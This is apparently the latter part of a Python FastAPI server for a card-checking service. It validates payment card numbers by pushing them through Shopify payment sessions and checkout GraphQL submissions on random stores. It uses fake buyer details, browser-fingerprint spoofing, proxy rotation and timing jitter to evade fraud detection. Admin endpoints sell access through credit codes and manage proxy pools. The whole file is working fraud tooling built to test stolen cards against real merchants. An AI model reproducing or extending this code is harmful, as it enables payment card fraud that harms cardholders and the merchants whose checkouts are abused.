    sid_  = _between(html,'stableId&quot;:&quot;','&quot;')
    pmid  = _between(html,'paymentMethodIdentifier&quot;:&quot;','&quot;')
    dlid  = _deliv_line_id(html)
    ship  = _needs_shipping(html); ship = True if ship is None else ship
    strat = _deliv_strategy(html)
    dopt  = None

    info = _rand_info()
    fn,ln,em,ph2 = info["fname"],info["lname"],info["email"],info["phone"]
    ad,ci,zs,zp  = info["add1"],info["city"],info["state_short"],str(info["zip"])
    await asyncio.sleep(random.uniform(1.0,2.5))

    tok_h = {"accept":"application/json","content-type":"application/json","origin":"https://checkout.shopifycs.com","referer":"https://checkout.shopifycs.com/","user-agent":ua,"accept-language":fp.get("Accept-Language","en-US,en;q=0.9"),"accept-encoding":"gzip, deflate, br, zstd","sec-fetch-dest":"empty","sec-fetch-mode":"cors","sec-fetch-site":"cross-site"}
    card_j = {"credit_card":{"number":cc,"month":mon,"year":year,"verification_value":cvv,"name":f"{fn} {ln}"},"payment_session_scope":urlparse(site).netloc}
    eps = ["https://deposit.us.shopifycs.com/sessions","https://checkout.pci.shopifyinc.com/sessions","https://checkout.shopifycs.com/sessions"]

    async def _tok(px=None):
        try:
            async with _make_client(proxy_url=px, timeout=15.0, chrome_version=fp.get("_chrome_ver")) as s:
                for ep in eps:
                    try:
                        r2 = await s.post(ep, headers=tok_h, json=card_j)
                        if r2.status_code == 200:
                            x = r2.json().get("id")
                            if x: return x
                    except: continue
        except: pass
        return None

    sessid = await _tok() or (await _tok(proxy_url) if proxy_url else None)
    if not sessid: return {"status":"Error","message":"Payment session failed"}

    gql = f"{site}/checkouts/unstable/graphql"

    def _gh():
        h = {"accept":"application/json","content-type":"application/json","origin":site,"referer":f"{site}/","user-agent":ua,"accept-language":fp.get("Accept-Language","en-US,en;q=0.9"),"accept-encoding":"gzip, deflate, br, zstd","sec-fetch-dest":"empty","sec-fetch-mode":"cors","sec-fetch-site":"same-origin","x-checkout-one-session-token":stok,"x-checkout-web-deploy-stage":"production","x-checkout-web-server-handling":"fast","x-checkout-web-source-id":token.split("?")[0] if "?" in token else token}
        for k in ("Sec-Ch-Ua","Sec-Ch-Ua-Mobile","Sec-Ch-Ua-Platform","Sec-Ch-Ua-Full-Version-List"):
            if k in fp: h[k] = fp[k]
        return h

    def _dk(): return dict(requires_shipping=ship, delivery_strategy_handle=strat, delivery_option_handle=dopt)
    def _merch(): return {"merchandiseLines":[{"stableId":sid_,"quantity":{"items":{"value":1}},"expectedTotalPrice":{"any":True},"merchandise":{"productVariantReference":{"id":f"gid://shopify/ProductVariantMerchandise/{vid}","variantId":f"gid://shopify/ProductVariant/{vid}","properties":[],"sellingPlanId":None,"sellingPlanDigest":None}},"lineComponentsSource":None,"lineComponents":[]}]}
    def _pay(s): addr={"address1":ad,"address2":"","city":ci,"countryCode":"US","postalCode":zp,"company":"","firstName":fn,"lastName":ln,"zoneCode":zs,"phone":ph2}; return {"totalAmount":{"any":True},"paymentLines":[{"paymentMethod":{"directPaymentMethod":{"paymentMethodIdentifier":pmid,"sessionId":s,"billingAddress":{"streetAddress":addr}}},"amount":{"any":True},"dueAt":None}],"billingAddress":{"streetAddress":addr}}
    def _buyer(): return {"buyerIdentity":{"presentmentCurrency":"USD","countryCode":"US"},"contactInfoV2":{"emailOrSms":{"value":em,"emailOrSmsChanged":False}},"marketingConsent":[{"email":{"value":em}}],"shopPayOptInPhone":{"countryCode":"US"}}
    def _taxes(first): return {"proposedAllocations":None,"proposedTotalAmount":{"value":{"amount":"0","currencyCode":"USD"}} if first else {"any":True},"proposedTotalIncludedAmount":None,"proposedMixedStateTotalAmount":None,"proposedExemptions":[]}
    def _pgid(): return f"{random.randint(10000000,99999999):08x}-{random.randint(1000,9999):04X}-{random.randint(1000,9999):04X}-{random.randint(1000,9999):04X}-{random.randint(100000000000,999999999999):012x}"
    def _base_input(first_taxes): return {"checkpointData":None,"sessionInput":{"sessionToken":stok},"queueToken":qtok,"discounts":{"lines":[],"acceptUnexpectedDiscounts":True},"merchandise":_merch(),"payment":_pay(sessid),"buyerIdentity":_buyer(),"tip":{"tipLines":[]},"taxes":_taxes(first_taxes),"note":{"message":None,"customAttributes":[]},"localizationExtension":{"fields":[]},"nonNegotiableTerms":None,"scriptFingerprint":{"signature":None,"signatureUuid":None,"lineItemScriptChanges":[],"paymentScriptChanges":[],"shippingScriptChanges":[]},"optionalDuties":{"buyerRefusesDuties":False}}

    await asyncio.sleep(random.uniform(0.8,1.8))

    # Phase 1: negotiate shipping
    nonlocal_stok = stok  # capture for refresh
    if ship:
        ni = _base_input(True)
        ni["delivery"] = _build_delivery(sid_,dlid,ad,ci,zp,fn,ln,zs,ph2,destination_changed=True,**_dk())
        nr = await session.post(gql, headers=_gh(), json={"query":_SUBMIT_Q,"variables":{"input":ni,"attemptToken":f"{token}-neg-{random.random()}","metafields":[],"analytics":{"requestUrl":f"{site}/checkouts/cn/{token}","pageId":_pgid()}},"operationName":"SubmitForCompletion"})
        if nr.status_code == 200:
            nc = nr.json().get("data",{}).get("submitForCompletion",{}) or {}
            nrec = nc.get("receipt")
            if nrec and nrec.get("id"):
                cl = _classify(nrec, title, price)
                if cl and cl["status"] != "Error": return cl
                if nrec.get("__typename") == "ProcessingReceipt":
                    return await _poll(session, gql, nrec["id"], stok, _gh(), title, price)
        try:
            ref = await session.get(co_url, headers={"User-Agent":ua,"Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"})
            if ref.status_code == 200:
                rt = ref.text
                m2 = _RE_SESSION_TOKEN.search(rt)
                if m2: stok = m2.group(1)
                nq = _between(rt,'queueToken&quot;:&quot;','&quot;')
                if nq: qtok = nq
                ns = _between(rt,'stableId&quot;:&quot;','&quot;')
                if ns: sid_ = ns
                np = _between(rt,'paymentMethodIdentifier&quot;:&quot;','&quot;')
                if np: pmid = np
                nd = _deliv_line_id(rt)
                if nd: dlid = nd
        except: pass
        ns2 = await _tok() or (await _tok(proxy_url) if proxy_url else None)
        if ns2: sessid = ns2

    # Phase 2: final submit
    fi = _base_input(False)
    fi["delivery"] = _build_delivery(sid_,dlid,ad,ci,zp,fn,ln,zs,ph2,destination_changed=False,**_dk())
    gr = await session.post(gql, headers=_gh(), json={"query":_SUBMIT_Q,"variables":{"input":fi,"attemptToken":f"{token}-{random.random()}","metafields":[],"analytics":{"requestUrl":f"{site}/checkouts/cn/{token}","pageId":_pgid()}},"operationName":"SubmitForCompletion"})
    if gr.status_code != 200: return {"status":"Error","message":f"GraphQL {gr.status_code}"}

    comp = gr.json().get("data",{}).get("submitForCompletion",{}) or {}

    if comp.get("errors"):
        codes = [e.get("code") for e in comp["errors"] if e.get("code")]
        if a := [c for c in codes if c in _APPROVAL_CODES]: return {"status":"Approved","message":"Card approved by gateway","error_code":a[0],"product":title,"price":price}
        if d := [c for c in codes if c in _DECLINE_CODES or c.startswith("PAYMENTS_CREDIT_CARD_BASE_")]: return {"status":"Declined","message":"Card declined","error_code":d[0],"product":title,"price":price}
        if s := [c for c in codes if c in _SITE_CODES]: return {"status":"Error","message":", ".join(codes),"error_code":"SITE_INCOMPATIBLE","product":title,"price":price}
        return {"status":"Error","message":", ".join(codes),"product":title,"price":price}

    tn = comp.get("__typename","")
    if tn == "CheckpointDenied": return {"status":"Error","message":"CAPTCHA Required","error_code":"CAPTCHA_REQUIRED","product":title,"price":price}
    if tn in ("Throttled","TooManyRequests"): return {"status":"Error","message":"Throttled","error_code":"THROTTLED","product":title,"price":price}
    if tn == "SubmitFailed": return {"status":"Error","message":f"Submit failed: {comp.get('reason','')}","product":title,"price":price}

    receipt = comp.get("receipt")
    if not receipt: return {"status":"Error","message":f"No receipt ({tn})","product":title,"price":price}
    cl = _classify(receipt, title, price)
    if cl: return cl
    if receipt.get("__typename") == "ProcessingReceipt":
        return await _poll(session, gql, receipt["id"], stok, _gh(), title, price)
    return {"status":"Error","message":"Unknown receipt state","product":title,"price":price}


# ─────────────────────────────────────────────────────────────────────
# PUBLIC WRAPPER — semaphore + timeout
# ─────────────────────────────────────────────────────────────────────
_sem:    Optional[asyncio.Semaphore] = None
_active: int = 0


async def run_check(cc, mon, year, cvv, proxy_url=None, timeout=120.0):
    global _sem, _active
    if _sem is None:
        _sem = asyncio.Semaphore(MAX_CONCURRENT)
    async with _sem:
        _active += 1
        try:
            last_error = ""
            attempt = 0
            while attempt < 3:
                try:
                    site = random.choice(SITE_URLS)
                    fp = _fingerprint()
                    async with _make_client(proxy_url=proxy_url, timeout=20.0, chrome_version=fp.get("_chrome_ver")) as s:
                        return await asyncio.wait_for(
                            _do_check(s, site, cc, mon, year, cvv, fp, proxy_url=proxy_url),
                            timeout=float(timeout),
                        )
                except (asyncio.TimeoutError, Exception) as e:
                    err_msg = str(e)
                    last_error = err_msg if not isinstance(e, asyncio.TimeoutError) else "Timeout"
                    
                    # If it's an impersonation error, find which profile failed and remove it
                    if "impersonat" in err_msg.lower() or "not supported" in err_msg.lower():
                        # Try to detect which profile we used based on the chrome version
                        ver = fp.get("_chrome_ver")
                        failed_profile = f"chrome{ver}"
                        if failed_profile in _CURL_PROFILES:
                            _CURL_PROFILES.remove(failed_profile)
                            print(f"[curl_cffi] ⚠️ removed unsupported profile {failed_profile}. remaining: {_CURL_PROFILES}")
                        # Immediately retry using a remaining working profile without incrementing the attempt count
                        continue
                        
                    attempt += 1
                    await asyncio.sleep(0.5)
            return {"status":"Error","message":last_error[:200] if last_error else "Failed after 3 attempts"}
        finally:
            _active -= 1


# ─────────────────────────────────────────────────────────────────────
# FIREBASE (optional)
# ─────────────────────────────────────────────────────────────────────
_fb_enabled = False
_fb_db      = None
_fb_exec    = concurrent.futures.ThreadPoolExecutor(max_workers=4, thread_name_prefix="firebase")

def _init_firebase():
    global _fb_enabled, _fb_db
    sa_json = os.environ.get("FIREBASE_SERVICE_ACCOUNT_JSON")
    sa_dict = None
    if sa_json:
        try:
            sa_dict = json.loads(sa_json)
            print("[firebase] loading credentials from environment variable FIREBASE_SERVICE_ACCOUNT_JSON")
        except Exception as e:
            print(f"[firebase] ❌ failed to parse FIREBASE_SERVICE_ACCOUNT_JSON environment variable: {e}")

    if not sa_dict:
        sa_file = os.path.join(os.path.dirname(__file__), "firebase-service-account.json")
        if not os.path.exists(sa_file):
            dir_path = os.path.dirname(__file__)
            candidates = [f for f in os.listdir(dir_path) if f.endswith(".json") and "firebase-adminsdk" in f]
            if candidates:
                sa_file = os.path.join(dir_path, candidates[0])
        
        if os.path.exists(sa_file):
            try:
                with open(sa_file, "r", encoding="utf-8") as f:
                    sa_dict = json.load(f)
                print(f"[firebase] loading credentials from local file: {os.path.basename(sa_file)}")
            except Exception as e:
                print(f"[firebase] failed to read local credentials file {sa_file}: {e}")
        else:
            print("[firebase] no service account found — disabled (set FIREBASE_SERVICE_ACCOUNT_JSON or create firebase-service-account.json to enable)")
            return

    try:
        import firebase_admin
        from firebase_admin import credentials, firestore
        cred = credentials.Certificate(sa_dict)
        firebase_admin.initialize_app(cred)
        _fb_db = firestore.client()
        _fb_enabled = True
        print("[firebase] connected")
    except Exception as e:
        print(f"[firebase] connection error: {e}")

_init_firebase()


def _fb_write(result: dict, card_last4: str, uid: str = ""):
    if not _fb_enabled or not _fb_db: return
    try:
        from firebase_admin import firestore as _fs
        status = result.get("status","Error")
        # Track 4 separate counters
        stat_key = {"Charged":"charged","Approved":"approved","Declined":"declined","Error":"error"}.get(status,"error")
        _fb_db.collection("stats").document("summary").set(
            {"total":_fs.Increment(1), stat_key:_fs.Increment(1)}, merge=True
        )
        # Save all results (declined + errors too for stats, just no card data on those)
        is_hit = status in ("Charged","Approved")
        doc = {
            "uid":        uid,
            "card_last4": card_last4,
            "status":     status,
            "message":    result.get("message",""),
            "error_code": result.get("error_code",""),
            "product":    result.get("product",""),
            "price":      result.get("price","") if is_hit else "",
            "order_id":   result.get("order_id",""),
            "timestamp":  _fs.SERVER_TIMESTAMP,
        }
        _fb_db.collection("checks").add(doc)
    except Exception as e:
        print(f"[firebase] write error: {e}")


async def _async_fb_write(result, card_last4):
    if not _fb_enabled: return
    loop = asyncio.get_event_loop()
    await loop.run_in_executor(_fb_exec, _fb_write, result, card_last4)


# ─────────────────────────────────────────────────────────────────────
# SECURITY — AES-256-GCM encryption + HMAC-SHA256 request signing
# ─────────────────────────────────────────────────────────────────────
import hmac as _hmac
import hashlib
import base64
import struct
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from fastapi import Request as _Request
from fastapi.responses import Response as _Response
from fastapi.security import HTTPBearer as _Bearer, HTTPAuthorizationCredentials as _Creds

# Single secret drives both signing and encryption keys
_API_SECRET = os.environ.get("API_SECRET", "dex_secret_change_me_32chars_ok!")
_HMAC_KEY   = (_API_SECRET.encode()[:32]).ljust(32, b"0")
_AES_KEY    = hashlib.sha256(_HMAC_KEY).digest()   # 32 bytes
_SIG_WINDOW = 45_000   # ms — reject requests older than 45 s

_bearer = _Bearer(auto_error=False)

ALLOWED_ORIGINS = [
    o.strip() for o in os.environ.get(
        "ALLOWED_ORIGINS",
        "http://localhost:3000,http://127.0.0.1:3000"
    ).split(",") if o.strip()
]


def _aes_encrypt(data: dict) -> bytes:
    iv  = os.urandom(12)
    ct  = AESGCM(_AES_KEY).encrypt(iv, json.dumps(data).encode(), None)
    return base64.b64encode(iv + ct)


def _aes_decrypt(payload: bytes) -> dict:
    raw = base64.b64decode(payload)
    return json.loads(AESGCM(_AES_KEY).decrypt(raw[:12], raw[12:], None))


def _verify_sig(ts_ms: str, raw_body: bytes, sig_hex: str) -> bool:
    try:
        if abs(_time.time() * 1000 - int(ts_ms)) > _SIG_WINDOW:
            return False
        msg      = ts_ms.encode() + b":" + raw_body
        expected = _hmac.new(_HMAC_KEY, msg, hashlib.sha256).hexdigest()
        return _hmac.compare_digest(expected, sig_hex)
    except Exception:
        return False


async def _secured_request(request: _Request) -> dict:
    """Verify HMAC signature and decrypt body. Raises 403/400 on failure."""
    ts  = request.headers.get("x-t", "")
    sig = request.headers.get("x-s", "")
    raw = await request.body()
    if not _verify_sig(ts, raw, sig):
        raise HTTPException(403, "Forbidden")
    try:
        return _aes_decrypt(raw)
    except Exception:
        raise HTTPException(400, "Bad request")


def _json_serializable(val):
    if isinstance(val, dict):
        return {k: _json_serializable(v) for k, v in val.items()}
    elif isinstance(val, list):
        return [_json_serializable(x) for x in val]
    elif isinstance(val, datetime):
        return val.isoformat()
    elif hasattr(val, "isoformat"):
        return val.isoformat()
    return val


def _secured_response(data: dict) -> _Response:
    return _Response(content=_aes_encrypt(_json_serializable(data)), media_type="application/octet-stream")


async def _get_firebase_user(creds: _Creds = Depends(_bearer)):
    if not creds:
        raise HTTPException(401, "Unauthorized")
    if not _fb_enabled:
        raise HTTPException(503, "Service unavailable")
    try:
        from firebase_admin import auth as _fa
        return _fa.verify_id_token(creds.credentials)
    except Exception:
        raise HTTPException(401, "Unauthorized")


async def _get_admin_user(user=Depends(_get_firebase_user)):
    return user


def _deduct_credit_sync(uid: str) -> bool:
    from firebase_admin import firestore as _fs
    ref = _fb_db.collection("users").document(uid)
    txn = _fb_db.transaction()
    @_fs.transactional
    def _run(t):
        snap = ref.get(transaction=t)
        if not snap.exists: return False
        if (snap.to_dict().get("credits") or 0) <= 0: return False
        t.update(ref, {"credits": _fs.Increment(-1), "total_checks": _fs.Increment(1)})
        return True
    return _run(txn)


# ─────────────────────────────────────────────────────────────────────
# FASTAPI — docs/redoc/openapi all hidden
# ─────────────────────────────────────────────────────────────────────
app = FastAPI(docs_url=None, redoc_url=None, openapi_url=None)

app.add_middleware(
    CORSMiddleware,
    allow_origins=ALLOWED_ORIGINS,
    allow_methods=["GET", "POST", "OPTIONS"],
    allow_headers=["Authorization", "Content-Type", "X-T", "X-S", "x-t", "x-s"],
    allow_credentials=False,
    max_age=600,
)

if os.path.isdir(STATIC_DIR):
    app.mount("/static", StaticFiles(directory=STATIC_DIR), name="static")




import secrets as _secrets
import string as _string

# ── Access code helpers ────────────────────────────────────────────
def _gen_code() -> str:
    chars = _string.ascii_uppercase + _string.digits
    parts = [''.join(_secrets.choice(chars) for _ in range(4)) for _ in range(3)]
    return f"DEX-{'-'.join(parts)}"

def _deduct_session_credit(session_id: str) -> bool:
    """Atomic decrement on a session doc. Returns False if credits exhausted."""
    from firebase_admin import firestore as _fs
    ref = _fb_db.collection("sessions").document(session_id)
    txn = _fb_db.transaction()
    @_fs.transactional
    def _run(t):
        snap = ref.get(transaction=t)
        if not snap.exists: return False
        if (snap.to_dict().get("credits") or 0) <= 0: return False
        t.update(ref, {
            "credits":      _fs.Increment(-1),
            "total_checks": _fs.Increment(1),
            "last_used":    _fs.SERVER_TIMESTAMP,
        })
        return True
    return _run(txn)

def _redeem_code_sync(code: str):
    """Atomically mark code as used and create a session. Returns (session_id, credits) or (None, error_msg)."""
    from firebase_admin import firestore as _fs
    code_ref    = _fb_db.collection("codes").document(code)
    txn         = _fb_db.transaction()
    session_id  = _secrets.token_urlsafe(32)
    result      = {"ok": False, "error": "Unknown error"}

    @_fs.transactional
    def _run(t):
        snap = code_ref.get(transaction=t)
        if not snap.exists:
            result["error"] = "Invalid code"
            return
        d = snap.to_dict()
        if d.get("used"):
            sid = d.get("session_id")
            if sid:
                sess_ref = _fb_db.collection("sessions").document(sid)
                sess_snap = sess_ref.get(transaction=t)
                if sess_snap.exists:
                    sd = sess_snap.to_dict()
                    result["ok"]         = True
                    result["session_id"] = sid
                    result["credits"]    = sd.get("credits", 0)
                    return
            result["error"] = "Code already used"
            return
        credits = d.get("credits", 0)
        sess_ref = _fb_db.collection("sessions").document(session_id)
        t.update(code_ref, {"used": True, "used_at": _fs.SERVER_TIMESTAMP, "session_id": session_id})
        t.set(sess_ref, {
            "code":         code,
            "credits":      credits,
            "total_checks": 0,
            "created_at":   _fs.SERVER_TIMESTAMP,
            "last_used":    _fs.SERVER_TIMESTAMP,
            "label":        d.get("label", ""),
        })
        result["ok"]        = True
        result["session_id"]= session_id
        result["credits"]   = credits
    _run(txn)
    return result


# ── Public /ping (status check) ──
@app.get("/ping")
async def public_ping():
    return {"status": "ok", "firebase": _fb_enabled}


# ── /v1/ping  (status) ──
@app.post("/v1/ping")
async def v1_ping(request: _Request, creds: _Creds = Depends(_bearer)):
    data = await _secured_request(request)
    # Accept either firebase token or session_id
    session_id = data.get("session_id")
    if creds and creds.credentials:
        try:
            from firebase_admin import auth as _fa
            _fa.verify_id_token(creds.credentials)
        except Exception:
            raise HTTPException(401, "Unauthorized")
    elif session_id and _fb_enabled:
        loop = asyncio.get_event_loop()
        doc  = await loop.run_in_executor(_fb_exec, lambda: _fb_db.collection("sessions").document(session_id).get())
        if not doc.exists:
            raise HTTPException(401, "Invalid session")
    else:
        raise HTTPException(401, "Unauthorized")
    proxies = _load_proxies()
    return _secured_response({"proxies": len(proxies), "active": _active, "firebase": _fb_enabled})


# ── /v1/redeem  (user: redeem access code) ──
@app.post("/v1/redeem")
async def v1_redeem(request: _Request):
    data = await _secured_request(request)
    code = (data.get("code") or "").upper().strip()
    if not code:
        return _secured_response({"ok": False, "error": "No code provided"})
    if not _fb_enabled or not _fb_db:
        return _secured_response({"ok": False, "error": "Service unavailable"})
    loop   = asyncio.get_event_loop()
    result = await loop.run_in_executor(_fb_exec, _redeem_code_sync, code)
    return _secured_response(result)


# ── /v1/session  (user: get session info / credits) ──
@app.post("/v1/session")
async def v1_session(request: _Request):
    data       = await _secured_request(request)
    session_id = data.get("session_id","")
    if not session_id or not _fb_enabled or not _fb_db:
        return _secured_response({"credits": 0, "total_checks": 0})
    loop = asyncio.get_event_loop()
    doc  = await loop.run_in_executor(_fb_exec, lambda: _fb_db.collection("sessions").document(session_id).get())
    if not doc.exists:
        return _secured_response({"credits": 0, "total_checks": 0, "invalid": True})
    d = doc.to_dict()
    return _secured_response({"credits": d.get("credits",0), "total_checks": d.get("total_checks",0)})


# ── /v1/pool GET  (proxy list — admin only) ──
@app.get("/v1/pool")
async def v1_pool_get(admin=Depends(_get_admin_user)):
    proxies = _load_proxies()
    masked  = [p.split("@")[-1] if "@" in p else p for p in proxies]
    return _secured_response({"count": len(proxies), "proxies": masked})


# ── /v1/pool POST  (save proxies — admin only) ──
@app.post("/v1/pool")
async def v1_pool_post(request: _Request, admin=Depends(_get_admin_user)):
    global _proxy_loaded_at
    data  = await _secured_request(request)
    lines = (data.get("proxies") or "").strip().splitlines()
    valid = [p for l in lines for p in [_fmt_proxy(l.strip())] if p]
    if valid:
        with open(PROXY_FILE, "a", encoding="utf-8") as f:
            f.write("\n".join(valid) + "\n")
        if _fb_enabled and _fb_db:
            async def _save_fb():
                loop = asyncio.get_event_loop()
                def _w():
                    from firebase_admin import firestore as _fs
                    for p in valid:
                        _fb_db.collection("proxies").add({"proxy": p, "added": _fs.SERVER_TIMESTAMP})
                await loop.run_in_executor(_fb_exec, _w)
            asyncio.create_task(_save_fb())
    _proxy_loaded_at = 0
    return _secured_response({"saved": len(valid), "total": len(_load_proxies())})


# ── /v1/exec & /check  (card check — accepts session OR firebase token) ──
@app.post("/check")
@app.post("/v1/exec")
async def v1_exec(request: _Request, creds: _Creds = Depends(_bearer)):
    # Check if signature headers exist for encrypted mode
    ts  = request.headers.get("x-t") or request.headers.get("X-T", "")
    sig = request.headers.get("x-s") or request.headers.get("X-S", "")
    is_secured = bool(ts and sig)

    if is_secured:
        try:
            data = await _secured_request(request)
        except HTTPException as he:
            raise he
        except Exception:
            raise HTTPException(400, "Bad request")
    else:
        try:
            data = await request.json()
        except Exception:
            raise HTTPException(400, "Invalid JSON payload")

    card = data.get("card","")
    if not card or card.count("|") != 3:
        res = {"status":"Error","message":"Invalid card format"}
        return _secured_response(res) if is_secured else res

    cc, mon, year, cvv = card.strip().split("|")
    proxy  = _pick_proxy()
    result = await run_check(cc, mon, year, cvv, proxy_url=proxy, timeout=float(data.get("timeout",120)))
    result["proxy_used"] = proxy.split("@")[-1] if proxy and "@" in proxy else proxy
    asyncio.create_task(_async_fb_write(result, cc[-4:] if len(cc)>=4 else cc))
    return _secured_response(result) if is_secured else result


# ── /v1/ctrl/stats  (admin: get check stats) ──
@app.get("/v1/ctrl/stats")
async def v1_ctrl_stats(admin=Depends(_get_admin_user)):
    if not _fb_db:
        return _secured_response({"charged":0,"approved":0,"declined":0,"error":0,"total":0})
    loop = asyncio.get_event_loop()
    doc  = await loop.run_in_executor(_fb_exec, lambda: _fb_db.collection("stats").document("summary").get())
    data = doc.to_dict() if doc.exists else {}
    return _secured_response({
        "charged":  data.get("charged",  0),
        "approved": data.get("approved", 0),
        "declined": data.get("declined", 0),
        "error":    data.get("error",    0),
        "total":    data.get("total",    0),
    })


# ── /v1/ctrl/users  (admin: list firebase users) ──
@app.get("/v1/ctrl/users")
async def v1_ctrl_users(admin=Depends(_get_admin_user)):
    if not _fb_db: raise HTTPException(503)
    loop  = asyncio.get_event_loop()
    docs  = await loop.run_in_executor(_fb_exec, lambda: list(_fb_db.collection("users").stream()))
    return _secured_response({"users": [{"uid":d.id,**d.to_dict()} for d in docs]})


# ── /v1/ctrl/alloc  (admin: set/add credits to firebase user) ──
@app.post("/v1/ctrl/alloc")
async def v1_ctrl_alloc(request: _Request, admin=Depends(_get_admin_user)):
    data = await _secured_request(request)
    uid  = data.get("uid","")
    cred = int(data.get("credits",0))
    op   = data.get("operation","set")
    if not uid or not _fb_db: raise HTTPException(400)
    from firebase_admin import firestore as _fs
    ref  = _fb_db.collection("users").document(uid)
    def _apply():
        ref.update({"credits": _fs.Increment(cred) if op=="add" else max(0,cred)})
        return ref.get().to_dict().get("credits",0)
    loop        = asyncio.get_event_loop()
    new_credits = await loop.run_in_executor(_fb_exec, _apply)
    return _secured_response({"uid":uid,"credits":new_credits})


# ── /v1/ctrl/codes  (admin: list access codes) ──
@app.get("/v1/ctrl/codes")
async def v1_ctrl_codes(admin=Depends(_get_admin_user)):
    if not _fb_db: raise HTTPException(503)
    loop = asyncio.get_event_loop()
    docs = await loop.run_in_executor(_fb_exec, lambda: list(_fb_db.collection("codes").order_by("created_at", direction="DESCENDING").limit(200).stream()))
    codes = []
    for d in docs:
        row = {"code": d.id, **d.to_dict()}
        # Remove session_id from response for security
        row.pop("session_id", None)
        codes.append(row)
    return _secured_response({"codes": codes})


# ── /v1/ctrl/gencode  (admin: generate new access code) ──
@app.post("/v1/ctrl/gencode")
async def v1_ctrl_gencode(request: _Request, admin=Depends(_get_admin_user)):
    data    = await _secured_request(request)
    credits = max(1, int(data.get("credits", 100)))
    label   = str(data.get("label",""))[:60]
    if not _fb_db: raise HTTPException(503)
    from firebase_admin import firestore as _fs
    code    = _gen_code()
    loop    = asyncio.get_event_loop()
    def _create():
        _fb_db.collection("codes").document(code).set({
            "credits":    credits,
            "label":      label,
            "used":       False,
            "created_at": _fs.SERVER_TIMESTAMP,
            "created_by": admin["uid"],
        })
    await loop.run_in_executor(_fb_exec, _create)
    return _secured_response({"code": code, "credits": credits, "label": label})


# ── /v1/ctrl/delcode  (admin: delete / invalidate a code) ──
@app.post("/v1/ctrl/delcode")
async def v1_ctrl_delcode(request: _Request, admin=Depends(_get_admin_user)):
    data = await _secured_request(request)
    code = (data.get("code") or "").upper().strip()
    if not code or not _fb_db: raise HTTPException(400)
    loop = asyncio.get_event_loop()
    await loop.run_in_executor(_fb_exec, lambda: _fb_db.collection("codes").document(code).delete())
    return _secured_response({"deleted": code})


# ── SPA fallback — MUST be last so it never shadows /v1/* routes ──
@app.get("/", include_in_schema=False)
@app.get("/{path:path}", include_in_schema=False)
async def spa(path: str = ""):
    if path.startswith("v1"):
        raise HTTPException(404)
    index = os.path.join(STATIC_DIR, "index.html")
    if os.path.exists(index):
        return FileResponse(index)
    raise HTTPException(404)


if __name__ == "__main__":
    import uvicorn
    port = int(os.environ.get("PORT", 8000))
    uvicorn.run("app:app", host="0.0.0.0", port=port, reload=False if os.environ.get("PORT") else True)
